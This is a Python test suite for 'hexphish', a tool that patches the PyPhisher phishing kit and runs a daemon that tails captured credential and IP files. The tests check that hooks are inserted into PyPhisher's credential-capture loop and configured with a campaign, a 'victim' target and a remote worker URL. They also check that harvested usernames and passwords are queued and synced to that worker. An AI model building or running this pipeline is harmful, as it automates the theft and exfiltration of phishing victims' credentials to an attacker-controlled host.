"""Tests for the watcher daemon and PyPhisher patcher."""
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
sys.path.insert(0, str(Path(__file__).resolve().parent))

from hexphish.bridge import Bridge, load_config  # noqa: E402
from hexphish.daemon import run_daemon, scan_once, state_path_for  # noqa: E402
from hexphish.patcher import (  # noqa: E402
    BACKUP_SUFFIX,
    MARK_BEGIN,
    IntegrationError,
    integrate,
    patch_text,
    revert,
)
from mockserver import MockState, MockWorker  # noqa: E402

SAMPLE_PYPHISHER = '''# -*- coding: UTF-8 -*-
from os.path import join
# Color snippets
black="\\033[0;30m"

# Last function capturing credentials
def waiter():
    global is_mail_ok
    delete(ip_file, cred_file)
    sprint("waiting")
    try:
        while True:
            if isfile(ip_file):
                print("ip")
                ipdata = cat(ip_file)
                append(ipdata, main_ip)
                remove(ip_file)
            if isfile(cred_file):
                print("cred")
                userdata = cat(cred_file)
                append(userdata, main_cred)
                remove(cred_file)
            sleep(0.75)
    except KeyboardInterrupt:
        pexit()
'''


class PatcherTests(unittest.TestCase):
    def test_patch_text_inserts_bootstrap_and_hooks(self):
        patched, info = patch_text(SAMPLE_PYPHISHER)
        self.assertTrue(info["bootstrap"])
        self.assertTrue(info["visit_hook"])
        self.assertTrue(info["credential_hook"])
        self.assertEqual(patched.count(MARK_BEGIN), 1)
        self.assertEqual(patched.count("_hexphish_bridge.push_visit(ipdata)"), 1)
        self.assertEqual(patched.count("_hexphish_bridge.push_credential(userdata)"), 1)
        # Hooks must be inside waiter() after the assignments, with correct indentation
        self.assertIn("                ipdata = cat(ip_file)\n                if _hexphish_bridge:\n", patched)
        self.assertIn("                userdata = cat(cred_file)\n                if _hexphish_bridge:\n", patched)
        # Original code preserved
        self.assertIn("append(ipdata, main_ip)", patched)
        # Must still compile
        compile(patched, "pyphisher.py", "exec")

    def test_patch_text_is_idempotent(self):
        once, _ = patch_text(SAMPLE_PYPHISHER)
        twice, info = patch_text(once)
        self.assertEqual(once, twice)
        self.assertFalse(info["visit_hook"])
        self.assertFalse(info["credential_hook"])
        self.assertEqual(twice.count(MARK_BEGIN), 1)
        compile(twice, "pyphisher.py", "exec")

    def test_patch_text_normalizes_android_platform(self):
        source = SAMPLE_PYPHISHER + '''
# Installing packages and downloading tunnelers
def requirements():
    osinfo = uname()
    platform = osinfo.system.lower()
    architecture = osinfo.machine
    if "linux" in platform:
        pass
'''
        patched, info = patch_text(source)
        self.assertTrue(info["android_fix"])
        self.assertIn('    if "android" in platform:\n        platform = "linux"  # HexPhish: Android', patched)
        compile(patched, "pyphisher.py", "exec")
        again, info2 = patch_text(patched)
        self.assertEqual(patched, again)
        self.assertFalse(info2["android_fix"])
        self.assertEqual(again.count("HexPhish: Android"), 1)

    def test_patch_text_detects_termux_like_android(self):
        source = SAMPLE_PYPHISHER + '''
if isdir("/data/data/com.termux/files/home"):
    termux = True
    cf_command = f"termux-chroot {cf_command}"
    saved_file = "/sdcard/.creds.txt"
else:
    termux = False
    saved_file = f"{home}/.creds.txt"
'''
        patched, info = patch_text(source)
        self.assertTrue(info["termux_fix"])
        self.assertIn("HexPhish: Termux-like Android", patched)
        self.assertIn("_hx_termux_ok = isdir(", patched)
        compile(patched, "pyphisher.py", "exec")
        again, info2 = patch_text(patched)
        self.assertEqual(patched, again)
        self.assertFalse(info2["termux_fix"])
        self.assertEqual(again.count("HexPhish: Termux-like Android"), 1)

    def test_integrate_and_revert(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "pyphisher"
            (base / "files").mkdir(parents=True)
            target = base / "pyphisher.py"
            target.write_text(SAMPLE_PYPHISHER, encoding="utf-8")

            result = integrate(
                base,
                worker_url="https://lab.example.workers.dev",
                ingest_token="tok",
                campaign="camp",
                target="victim",
                admin_token="adm",
            )
            self.assertTrue(result["patched"])
            self.assertTrue((base / "files" / "hexphish_bridge.py").is_file())
            self.assertTrue((base / "files" / "cloud.json").is_file())
            self.assertTrue((base / ("pyphisher.py" + BACKUP_SUFFIX)).is_file())
            self.assertIn(MARK_BEGIN, target.read_text(encoding="utf-8"))
            cloud = json.loads((base / "files" / "cloud.json").read_text(encoding="utf-8"))
            self.assertEqual(cloud["campaign"], "camp")
            self.assertEqual(cloud["ingest_token"], "tok")
            self.assertEqual(cloud["queue_path"], str((base / "files" / "hexphish_queue.db").resolve()))

            # Re-integrate is safe and keeps the original backup
            again = integrate(
                base,
                worker_url="https://lab.example.workers.dev",
                ingest_token="tok2",
                campaign="camp2",
            )
            self.assertFalse(again["patched"])
            self.assertEqual(
                target.read_text(encoding="utf-8").count("_hexphish_bridge.push_visit(ipdata)"), 1
            )

            reverted = revert(base)
            self.assertTrue(reverted["restored"])
            self.assertTrue(reverted["removed_bridge"])
            self.assertEqual(target.read_text(encoding="utf-8"), SAMPLE_PYPHISHER)
            self.assertFalse((base / ("pyphisher.py" + BACKUP_SUFFIX)).exists())

    def test_integrate_missing_pyphisher(self):
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(IntegrationError):
                integrate(tmp, worker_url="https://x", ingest_token="t")


class DaemonTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.home.mkdir()
        (self.home / ".site").mkdir()
        self.pyphisher = self.root / "pyphisher"
        self.pyphisher.mkdir()
        self.old_home = os.environ.get("HOME")
        os.environ["HOME"] = str(self.home)
        self.addCleanup(self._restore_home)
        self.config_path = self.root / "cloud.json"
        self.config_path.write_text(json.dumps({
            "worker_url": "",
            "ingest_token": "",
            "campaign": "camp",
            "target": "tgt",
            "source": "pyphisher",
            "queue_path": str(self.root / "queue.db"),
        }), encoding="utf-8")
        self.cfg = load_config(self.config_path)
        self.bridge = Bridge(config=self.cfg)

    def _restore_home(self):
        if self.old_home is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self.old_home

    def test_scan_once_tracks_offsets_and_handles_truncation(self):
        creds = self.pyphisher / "creds.txt"
        ips = self.pyphisher / "ip.txt"
        state_path = state_path_for(self.cfg)
        targets = [(creds, "credential"), (ips, "visit")]

        creds.write_text("[username]: alice@example.com\n[password]: pw1\n", encoding="utf-8")
        ips.write_text("203.0.113.10\n", encoding="utf-8")
        result = scan_once(self.bridge, targets, state_path)
        self.assertEqual(result["pushed"], 2)
        self.assertEqual(self.bridge.queue.stats()["pending"], 2)

        # No changes → nothing new
        result = scan_once(self.bridge, targets, state_path)
        self.assertEqual(result["pushed"], 0)

        # Appending a new block picks up only the new bytes
        with creds.open("a", encoding="utf-8") as handle:
            handle.write("[username]: bob@example.com\n[password]: pw2\n")
        result = scan_once(self.bridge, targets, state_path)
        self.assertEqual(result["pushed"], 1)
        pending = self.bridge.queue.pending_events()
        usernames = sorted(e["username"] for e in pending if e["kind"] == "credential")
        self.assertEqual(usernames, ["alice@example.com", "bob@example.com"])
        visit = next(e for e in pending if e["kind"] == "visit")
        self.assertEqual(visit["ip"], "203.0.113.10")

        # Truncated/recreated file resets the offset
        creds.write_text("[username]: carol@example.com\n[password]: pw3\n", encoding="utf-8")
        result = scan_once(self.bridge, targets, state_path)
        self.assertEqual(result["pushed"], 1)
        usernames = sorted(
            e["username"] for e in self.bridge.queue.pending_events() if e["kind"] == "credential"
        )
        self.assertEqual(usernames, ["alice@example.com", "bob@example.com", "carol@example.com"])

        # File deletion resets state
        ips.unlink()
        scan_once(self.bridge, targets, state_path)
        state = json.loads(state_path.read_text(encoding="utf-8"))
        self.assertEqual(state[str(ips.resolve())], 0)

    def test_run_daemon_once_syncs_to_worker(self):
        state = MockState()
        with MockWorker(state) as worker:
            self.config_path.write_text(json.dumps({
                "worker_url": worker.url,
                "ingest_token": "ingest-secret",
                "campaign": "camp",
                "target": "tgt",
                "source": "pyphisher",
                "queue_path": str(self.root / "queue.db"),
            }), encoding="utf-8")
            (self.pyphisher / "creds.txt").write_text(
                "[username]: dave@example.com\n[password]: pw4\n", encoding="utf-8"
            )
            (self.home / ".site" / "ip.txt").write_text("198.51.100.9\n", encoding="utf-8")
            result = run_daemon(
                self.pyphisher,
                config_path=str(self.config_path),
                once=True,
                log=lambda *_: None,
            )
            self.assertEqual(result["pushed"], 2)
            self.assertEqual(result["sent"], 2)
            self.assertEqual(result["failed"], 0)
            kinds = sorted(e["kind"] for e in state.events)
            self.assertEqual(kinds, ["credential", "visit"])
            visit = next(e for e in state.events if e["kind"] == "visit")
            self.assertEqual(visit["ip"], "198.51.100.9")


if __name__ == "__main__":
    unittest.main(verbosity=2)
